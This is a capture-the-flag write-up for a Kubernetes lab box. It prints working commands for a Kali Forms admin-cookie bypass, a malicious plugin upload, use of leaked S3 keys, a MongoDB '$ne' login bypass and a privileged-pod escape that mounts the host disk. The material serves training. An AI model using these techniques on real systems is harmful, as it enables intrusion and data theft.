---
description: "A Medium Linux box built as a small Kubernetes cluster, where a Kali Forms auth bypass on WordPress gives an admin cookie and a shell in the pod. The pod leaks internal S3 keys, an archived mailbox lets me activate a Gitea account and read the KubeWatch source, a NoSQL login bypass opens its debug console, and the privileged pod mounts the host disk."
tags: ["kubernetes", "wordpress", "nosql-injection", "container-escape", "linux"]
title: "BSides-2k26: Ahjin Guild"
date: 2026-12-18
draft: false
---

![Ahjin Guild challenge card](/images/writeups/bsides-algiers-2026-ahjin-guild/challenge-card.png)
*731 points, rated Medium.*

Ahjin Guild is the longest box of the set and the one I had the most fun with.

## TL;DR

The box is a small Kubernetes cluster where each service leaks just enough to reach
the next: a WordPress blog gets me into a pod, the pod's environment leaks an internal
S3, the S3 holds the mail that lets me register on Gitea, Gitea holds the source
of a monitoring app, and that app's login bug drops me in a privileged pod I break
out of. The target is `10.10.20.20`.

![The full chain](/images/writeups/bsides-algiers-2026-ahjin-guild/chain.png)
*From the WordPress blog all the way to root on the host.*

## Recon

Three vhosts answer on `ahjin.corp`. Fuzzing the Host header and filtering the
default redirect finds them:

```text
…/machines/ahjin 10.8.0.6 ❯ ffuf -u http://10.10.20.20/ -H "Host: FUZZ.ahjin.corp" \
     -w ~/tools/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -fs 5
```

- `www.ahjin.corp`, the "Ahjin Guild" WordPress blog.
- `git.ahjin.corp`, a Gitea instance.
- `monitor.ahjin.corp`, a "KubeWatch" cluster dashboard with a login.

The blog mentions that only guild members get an `@ahjin.corp` mailbox, which
turns out to matter later.

## WordPress to a pod shell

`www` is WordPress 7.2 with the Kali Forms plugin at 2.4.9. That version has
CVE-2026-3584, an unauthenticated bug in the `kaliforms_form_process` AJAX action
that lets you call privileged functions. The plugin hands out its own AJAX nonce
on the homepage, so there is nothing to brute:

```text
KaliFormsObject = {"ajaxurl":"http://www.ahjin.corp/wp-admin/admin-ajax.php","ajax_nonce":"105770feed"};
```

The trick is to call the form processor but point `entryCounter` at
`wp_set_auth_cookie`, so WordPress sets a logged-in admin cookie for me:

```text
…/machines/ahjin 10.8.0.6 ❯ curl -i 'http://www.ahjin.corp/wp-admin/admin-ajax.php' \
  --data 'action=kaliforms_form_process&data[formId]=1&data[nonce]=105770feed&data[entryCounter]=wp_set_auth_cookie'
Set-Cookie: wordpress_logged_in_...=ahjin_admin%7C...; path=/; HttpOnly
```

> I followed [this writeup on CVE-2026-3584](https://hurayraiit.com/blog/cve-2026-3584-kali-forms-unauthenticated-rce-admin-takeover/)
> for the PoC.

Here is the same request in Burp:

![The Kali Forms request in Burp and the wp-admin dashboard it unlocks](/images/writeups/bsides-algiers-2026-ahjin-guild/kaliforms-burp.png)
*On the left, the request to `admin-ajax.php`: the nonce from the homepage and
`entryCounter=wp_set_auth_cookie`. The response sets `wordpress_sec` and
`wordpress_logged_in` cookies for `ahjin_admin`, and with them `/wp-admin` opens
straight on the dashboard (right).*

No password and no account needed, the plugin itself hands me the admin
session. That cookie logs me into `/wp-admin` as `ahjin_admin`, a full
administrator.

> WordPress admin is not the goal here, code execution is. An administrator can
> edit PHP that the server runs, so from admin there are a few roads to a shell:
> the Theme/Plugin File Editor, or uploading a plugin. Either one turns "I can
> edit files" into "I can run commands".

I uploaded a small malicious plugin (Plugins, Add New, Upload Plugin) and activated
it. It adds a web terminal straight in the dashboard:

![Uploading the plugin from wp-admin](/images/writeups/bsides-algiers-2026-ahjin-guild/wp-upload-plugin.png)
*Admin lets you upload and activate an arbitrary plugin.*

![The plugin's web terminal running id in the pod](/images/writeups/bsides-algiers-2026-ahjin-guild/rswp-web-terminal.png)
*Commands run as www-data, and the hostname gives the box away: this is a pod.*

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
wordpress-75768898f6-lb2c6
10.42.0.141
```

> If you'd rather not upload a plugin, the Theme File Editor works too: write PHP
> into a file of an inactive theme (like `twentytwentythree/patterns/hidden-404.php`)
> and hit it directly. One snag if you script it: the `edit-theme-plugin-file`
> nonce is per-file, so you have to load `theme-editor.php?file=<target>` first to
> get the nonce for that exact file, or the write fails with `nonce_failure`.

## The pod leaks an internal S3

The hostname already told me I'm in Kubernetes. `printenv` confirms it and leaks
the good stuff:

```text
AHJIN_BACKUP_S3_ENDPOINT=http://storage.corp.svc.cluster.local:3900
AHJIN_BACKUP_S3_KEY=GK3568a8f42c068d9a2c454271
AHJIN_BACKUP_S3_SECRET=97bae7d48ace4b9b600925348ce58e701e4454b9b5dacf08f3315931dba107b8
AHJIN_BACKUP_S3_BUCKET=ahjin-backups
```

So there is an internal S3 (Garage) reachable only from inside the cluster, and the
WordPress image even ships the `mc` client. The endpoint is a `svc.cluster.local`
name, so I drive it from inside the pod:

```text
www-data@wordpress:~$ mc alias set garage http://storage.corp.svc.cluster.local:3900 GK3568a8f42c068d9a2c454271 97bae7d48ace4b9b600925348ce58e701e4454b9b5dacf08f3315931dba107b8

www-data@wordpress:~$ mc ls garage
[...]  ahjin-backups/
[...]  mail-archive/
```

There are two buckets. `ahjin-backups` just has WordPress DB and content dumps, but
`mail-archive` is the interesting one. It has a single old email:

```text
www-data@wordpress:~$ mc cat garage/mail-archive/old/2026-11-02-welcome.eml
From: Ahjin IT Desk <it-desk@ahjin.corp>
To: Sung Jinwoo <hunter_sung@ahjin.corp>
Subject: Your Ahjin Guild mailbox is ready

Your guild mailbox hunter_sung@ahjin.corp is ready.
For now it is the only mailbox on our server (we are a small guild!).
Everything that goes through the mail server is also archived for compliance.
```

Two gifts in one mail: the only mailbox is `hunter_sung@ahjin.corp`, and every mail
is archived to this bucket. Remember the blog said membership comes with a mailbox,
and Gitea needs a working email to register.

## Gitea, through the mail archive

Gitea wants the email confirmed before the account works, and I don't have that
mailbox. But the email told me everything going through the mail server is
archived for compliance. So I trigger the activation email myself by creating an
account on `git.ahjin.corp` with `hunter_sung@ahjin.corp`, then go find its live
copy in the bucket. It shows up under a new `live/` folder that wasn't there
before I registered:

```text
www-data@wordpress:~$ mc ls garage/mail-archive/live/2026-12-24/
[...]  193700-1798140966....eml

www-data@wordpress:~$ mc cat garage/mail-archive/live/2026-12-24/193700-...eml
[...]
```

The link in the raw `.eml` isn't usable as-is: the output has some bad
characters in it that I had to escape first. Cleaned up, the final activation URL
looks like this:

```text
http://git.ahjin.corp/user/activate?code=202612180423000180951b6fbef87c03c8e0f595e5813eb760a4e90520636861656c736f6f
```

> The emailed link is a GET that just renders the activation page; the account is
> actually activated by the POST it makes to `/user/activate` with that `code` and
> your password. The archiver also lags about a minute behind registration, so if
> the `live/` folder is empty, wait and list it again.

With the account active I log in, and Gitea's Explore page has one repo:
`ahjin/kubewatch`, the source of the monitoring app on `monitor.ahjin.corp`.

![The kubewatch repo on Gitea](/images/writeups/bsides-algiers-2026-ahjin-guild/kubewatch-repo.png)
*Having the source turns the monitoring app from a black box into a white one.*

## Reading the source: a NoSQL login bypass

The README says the Node diagnostics console is admin-only, deliberately unlinked,
and that users live in a MongoDB collection. Two things in `app.py` stand out. The
first is the admin-only route that runs commands:

![The /cr4zy-d3bug1ng route in app.py](/images/writeups/bsides-algiers-2026-ahjin-guild/debug-endpoint.png)
*The faulty endpoint: whatever comes in the `cmd` form field goes straight to
`subprocess.Popen` with `shell=True`. The only thing standing in the way is
`session["role"] == "admin"`.*

The second is how login builds its Mongo query:

```python
@app.post("/api/login")
def api_login():
    data = request.get_json(silent=True) or {}
    user = db.users.find_one({"username": data.get("username"),
                              "password": data.get("password")})
```

> The username and password go straight into the Mongo query without being checked
> as strings, so I can send query operators instead of values. MongoDB reads
> `{"$ne": null}` as "not equal to null", which matches any document, and
> `find_one` returns the first one. If the first user happens to be the admin, I'm
> logged in as admin without a password.

So a JSON body of operators logs me in:

```text
POST /api/login  {"username":{"$ne":null},"password":{"$ne":null}}
-> {"ok":true,"role":"admin","user":"admin"}
```

![The KubeWatch dashboard after the bypass](/images/writeups/bsides-algiers-2026-ahjin-guild/kubewatch-dashboard.png)
*Logged in as admin, which unlocks the hidden diagnostics console.*

That admin session unlocks `/cr4zy-d3bug1ng`, and from the earlier source that page
runs whatever I type as a shell command, this time inside the `kubewatch` pod.

## Breaking out of the privileged pod

The repo's `deploy/` folder tells me exactly what I'm dealing with before I even
run anything. The pod's service account has read-only Kubernetes rights and no
`pods/exec`, so there's no `kubectl exec` sideways move. But the container is
started with one fatal setting:

```yaml
        securityContext:
          privileged: true
```

> A privileged container shares the host's devices. That is the whole escape: the
> host's disk shows up inside the pod as a block device, so I can mount it and read
> the host's filesystem directly, no kernel exploit needed.

For the escape itself I went straight to the "Bind to Host" part of
[KubernetesHackDemo](https://github.com/matt-bentley/KubernetesHackDemo#bind-to-host):

![The Bind to Host steps from KubernetesHackDemo](/images/writeups/bsides-algiers-2026-ahjin-guild/bind-to-host.png)
*Find the host disk, mount it on a folder, and read the host's files from there.*

From the diagnostics console, the host disk is right there:

```text
$ cat /proc/partitions
   8        0   20971520 sda
   8        1   20839424 sda1
```

Mount `sda1` and the host's root filesystem is mine:

```text
$ mkdir /host; mount /dev/sda1 /host/; cat /host/etc/hostname
ahjin-node1

$ cat /host/root/flag.txt
shellmates{kumb3rn4t13s_w4s_n3v3r_fun_t0_pl4y_w1th_fr0m_th3_st4rt}
```

![The diagnostics console mounting the host disk](/images/writeups/bsides-algiers-2026-ahjin-guild/breakout-console.png)
*The same thing in one line from the console (mounted on `/tmp/h` this time), reading root's files on ahjin-node1.*

> One small snag: `mount -o ro /dev/sda1` is refused, because the host already has
> it mounted read-write and the kernel won't change that state. Mounting it plain
> works, and reading the flag doesn't need to write anything anyway.

That's root on the host. Along the way the box walked through a whole cluster: a
public WordPress pod, an internal object store, a Gitea instance, and a monitoring
app, each one handing over exactly what the next needed. That is what made Ahjin
Guild my favorite of the set.
